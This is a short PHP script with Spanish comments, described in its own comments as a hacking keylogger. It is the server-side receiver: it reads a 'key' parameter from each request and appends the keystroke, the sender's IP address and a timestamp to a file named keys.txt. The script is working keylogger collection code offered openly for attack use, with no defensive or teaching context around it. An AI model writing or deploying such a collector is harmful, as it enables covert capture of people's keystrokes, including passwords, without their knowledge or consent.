<?php
//este php es para hacking, es un keylogger q recoge las teclas pulsadas por el user 
if (isset($_GET['key'])) {
    $key = $_GET['key']; //coge la tecla
    $ip = $_SERVER['REMOTE_ADDR']; //la ip del user
    $time = date("Y-m-d H:i:s"); //monta la fecha

    $log = "$time | $ip | tecla: $key\n"; // lo pone todo en una linea

    file_put_contents("keys.txt", $log, FILE_APPEND); //lo guarda aqui
}
?>
